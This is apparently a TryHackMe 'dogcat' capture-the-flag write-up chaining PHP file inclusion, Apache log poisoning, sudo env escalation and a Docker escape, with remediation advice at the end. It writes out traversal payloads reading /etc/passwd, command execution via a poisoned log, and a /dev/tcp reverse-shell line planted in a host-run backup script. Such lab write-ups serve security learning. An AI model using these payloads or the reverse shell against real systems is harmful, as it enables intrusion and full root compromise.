---
title: "TryHackMe: dogcat — LFI to RCE to Root"
date: 2026-12-03 15:30:00 +0530
categories: [TryHackMe, File Inclusion]
tags: [tryhackme, lfi, rce, log-poisoning, privilege-escalation, docker, burp-suite]
image:
  path: /assets/img/posts/covers/dogcat_lfi_rce_root_cover_titled.png
  alt: "dogcat — LFI to RCE to Root"
description: "A PHP image gallery includes user-controlled files. Abuse the view/ext parameters for LFI, poison the Apache access log for RCE, land a reverse shell, and escalate to root via sudo env — then pivot through a host-mounted backup script."
---

**Platform:** TryHackMe  
**Category:** File Inclusion → RCE → Privilege Escalation  
**Difficulty:** Medium  
**Date:** 2026-12-03

---

## 🎯 Objective

`dogcat` is a PHP app that serves pictures of dogs or cats through a `view`
parameter. The goal is to abuse the file-inclusion flaw to read local files,
turn that into remote code execution, get a shell, and escalate to root on the
underlying Docker host.

## 🔍 Recon & Analysis

Host discovery and a port scan:

```
ping -c 3 <target>
nmap <target>
```

| Port | Service | Notes |
|------|---------|-------|
| 22/tcp | ssh | OpenSSH |
| 80/tcp | http | Apache/2.4.38 (Debian), PHP/7.4.3 |

Header check confirmed the stack:

```
curl -I http://<target>
# Server: Apache/2.4.38 (Debian)
# X-Powered-By: PHP/7.4.3
```

![Ping, nmap port scan, and curl -I showing Apache 2.4.38 and PHP 7.4.3](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/01-recon-nmap-curl.png)

The app ("a gallery of various dogs or cats") loads images with a `view`
parameter — `?view=dog` renders `dog.php`, `?view=cat` renders `cat.php`. This
pattern strongly suggests the value flows into a PHP `include()` with a `.php`
extension appended on the server side.

![dogcat gallery app showing "A dog" / "A cat" buttons and a sample dog photo](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/02-dogcat-app.png)

## 💥 Exploitation

### 1. Local File Inclusion

Traversal in `view` triggers an error that leaks the include logic:

```
/?view=dog/../../../../../../../etc/passwd
```

Response:

```
Warning: include(dog/../../../../../../etc/passwd.php): failed to open stream:
No such file or directory in /var/www/html/index.php on line 24
```

![Browser showing the include() warning when traversing to /etc/passwd without bypassing the .php suffix](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/03-lfi-php-append-error.png)

So the app appends `.php` — the raw file can't be read yet.

### 2. Bypassing the extension filter (`ext` parameter)

A second parameter, `ext`, controls the appended extension. Setting it empty
removes the forced `.php`:

```
/?view=dog/../../../../../../../etc/passwd&ext=
```

`/etc/passwd` dumped successfully → **LFI confirmed**.

![Browser rendering the dumped /etc/passwd contents after setting ext= empty](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/04-ext-bypass-passwd.png)

### 3. RCE via Apache log poisoning

First confirm the access log is readable through the LFI:

```
/?view=dog/../../../../../../../var/log/apache2/access.log&ext=
```

![Browser rendering the raw Apache access.log contents via the LFI](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/05-access-log-read.png)

Then poison the log — in Burp Repeater, set the request's `User-Agent` header
to a short PHP one-liner that calls `passthru()` on a `cmd` GET parameter, so
whatever gets logged in that header is live PHP once the log is re-included.

![Burp Repeater with the planted PHP passthru() payload in the User-Agent header, logged into access.log](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/06-log-poisoning.png)

Re-including the log now executes the injected PHP. Passing a command:

```
/?view=dog/../../../../../../../var/log/apache2/access.log&cmd=id&ext=
```

Response:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![Burp Repeater response with &cmd=id executed, returning uid=33(www-data)](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/07-rce-id-www-data.png)

**RCE as `www-data` confirmed.**

### 4. Reverse shell

With a listener running (`nc -lvnp 9001`), the `cmd` parameter was used to run
a short PHP one-liner that opens a TCP socket back to the listener and execs a
shell over the three duplicated file descriptors — the standard
`fsockopen`/`exec` PHP reverse-shell pattern.

![Browser address bar with the fsockopen/exec reverse-shell one-liner passed via cmd=](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/08-reverse-shell-payload.png)

An interactive shell lands as `www-data`.

### 5. Post-exploitation enumeration

```
www-data@...:/var/www/html$ ls
# cat.php  cats  dog.php  dogs  flag.php  index.php  style.css

find / -user root -perm /4000 2>/dev/null
# /bin/mount /bin/su /bin/umount /usr/bin/chfn /usr/bin/newgrp
# /usr/bin/passwd /usr/bin/chsh /usr/bin/gpasswd /usr/bin/sudo

sudo -l
# (root) NOPASSWD: /usr/bin/env

find / -type f -name "flag*.txt" 2>/dev/null
# /var/www/flag2_QMW7JvaY2LvK.txt
# /root/flag3.txt
```

![Reverse shell as www-data: ls, SUID binaries, and sudo -l showing NOPASSWD on /usr/bin/env](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/09-enum-suid-sudo.png)

![GTFOBins env page checked for reference, alongside the find for flag*.txt turning up flag2 and flag3](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/10-find-flags.png)

### 6. Privilege escalation — `sudo env` (GTFOBins)

`www-data` may run `/usr/bin/env` as root without a password, and `env` can
spawn a shell:

```
sudo env /bin/sh
id
# uid=0(root) gid=0(root) groups=0(root)
```

Root obtained. `ls -la /` shows a `.dockerenv` file → this is a **Docker
container**.

![Root shell: id showing uid=0(root), and ls -la / revealing the .dockerenv file](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/11-root-dockerenv.png)

### 7. Container → host

Enumerating mounts revealed a host disk mapped inside the container:

```
mount | grep xvda
# /dev/xvda2 on /opt/backups type ext4 (rw,relatime,data=ordered)

cd /opt/backups && ls
# backup.sh  backup.tar

./backup.sh
# tar: /root/container/backup/backup.tar: Cannot open: No such file or directory
```

![df -h and mount output confirming /opt/backups is the host disk, with backup.sh and backup.tar listed](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/12-opt-backups-files.png)

![Running backup.sh and getting the tar error referencing a host-only path](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/13-backup-sh-tar-error.png)

`backup.sh` references a host path (`/root/container/backup/`) and is run as
root on the host via a scheduled job. Because `/opt/backups` is writable from
the container, a reverse-shell command was placed into `backup.sh`; when the
host executed it, a root shell connected back:

```
nc -lvnp 9002
# Connection received from <target>
# root@...:/opt/backups#
# cd /root && ls  →  flag3.txt
```

![Host-level root shell connecting back from the planted backup.sh, with flag3.txt in /root](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/14-host-root-flag3.png)

> *Note: the exact one-liner written into `backup.sh` comes from my own notes
> and is not reproduced from the official solution.*

### 8. Confirming the pivot and chasing the final flag

Re-running the same escape from a fresh container shell, a listener is set up
on the attack box first:

```
ip a
nc -lvnp 9001
# Listening on 0.0.0.0 9001
```

![Attack box network interfaces and a netcat listener started on port 9001](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/15-recon-nc-listener.png)

Back in the container (as `www-data`), the same `sudo -l` misconfiguration is
confirmed, then `sudo env /bin/bash -i` is used to get a root shell inside the
container, and the reverse-shell one-liner is appended into `backup.sh`:

```
www-data@<container-id>:/opt/backups$ sudo -l
# (root) NOPASSWD: /usr/bin/env

www-data@<container-id>:/opt/backups$ sudo env /bin/bash -i
root@<container-id>:/opt/backups# cat backup.sh
#!/bin/bash
tar cf /root/container/backup/backup.tar /root/container
bash -i >& /dev/tcp/<attacker-ip>/9001 0>&1

root@<container-id>:/opt/backups# ./backup.sh
tar: /root/container/backup/backup.tar: Cannot open: No such file or directory
tar: Error is not recoverable: exiting now
```

![Root shell inside the container: sudo -l, sudo env /bin/bash -i, and the planted reverse-shell line in backup.sh](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/17-sudo-env-backup-planted.png)

The `tar` error is expected — it's a host-only path — but the scheduled job
that runs `backup.sh` as root **on the host** still executes the appended
line, and the listener catches a connection:

```
Connection received on <host-ip> 59860
bash: cannot set terminal process group (2757): Inappropriate ioctl for device
bash: no job control in this shell
root@dogcat:~#
```

Note the hostname change from the container's random ID to `dogcat` — this is
the actual Docker **host**, not the container. Listing the home directory
turns up a new file and a directory worth digging into:

```
root@dogcat:~# ls
container
flag4.txt
```

![Host-level root shell (hostname "dogcat"), ls showing "container" and "flag4.txt" in /root](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/18-host-root-flag4-container-dir.png)

`flag4.txt` is the flag picked up at this stage. The `container` directory —
the same path `backup.sh` tries to archive — looks like it holds the backed-up
application/container filesystem, so it's the next place to check for
anything beyond `flag4`:

```
find /root/container -type f
grep -ri flag /root/container -r
docker ps -a
docker images
```

*(Enumeration of `/root/container` and any Docker images on the host is still
in progress — I'll update this section once that's confirmed.)*

![Shell showing /opt/backups contents and container ls output](/assets/img/posts/images/tryhackme-dogcat-lfi-to-rce-to-root/16-shell-container-ls.png)

## 🧠 Root Cause

- **Unsanitised include:** user-controlled `view` (and `ext`) flow directly into
  a PHP `include()`, allowing path traversal and arbitrary file read.
- **Log poisoning → RCE:** an attacker-controlled header (`User-Agent`) is
  written to a log that is itself includable, so injected PHP executes.
- **Sudo misconfiguration:** `NOPASSWD` on `env` is a trivial root shell
  (a classic GTFOBins binary).
- **Weak container boundary:** a host directory is mounted writable into the
  container and a root-owned host script runs from it, enabling escape.

## 🛡️ Remediation

- Never pass user input into `include()`/`require()`. Use a strict allowlist
  (map `dog`/`cat` to fixed paths) and `basename()` the input.
- Disable `allow_url_include`, set `open_basedir`, and strip traversal
  sequences.
- Treat log files as untrusted; never include them, and validate/encode logged
  headers.
- Apply least privilege in sudoers — avoid shell-spawning binaries like `env`.
- Don't mount host directories writable into containers; don't execute host
  scripts that live on container-writable paths; run containers as non-root.

## 📝 Key Takeaways

- An extension filter that only appends `.php` falls apart when a second
  parameter controls the suffix.
- LFI + a readable, poisonable log is a reliable path to RCE.
- `sudo -l`, SUID binaries, and GTFOBins are the first privesc checks.
- A `.dockerenv` plus host mounts is a strong hint to hunt for a container
  escape.

## 🔗 References

- [OWASP: Testing for Local File Inclusion](https://owasp.org/www-project-web-security-testing-guide/)
- [GTFOBins: env](https://gtfobins.github.io/gtfobins/env/)
- [TryHackMe: dogcat](https://tryhackme.com/room/dogcat)

---

*Originally published in my [web-security-writeups](https://github.com/R4ravan/web-security-writeups/blob/main/tryhackme/dogcat.md) repository.*
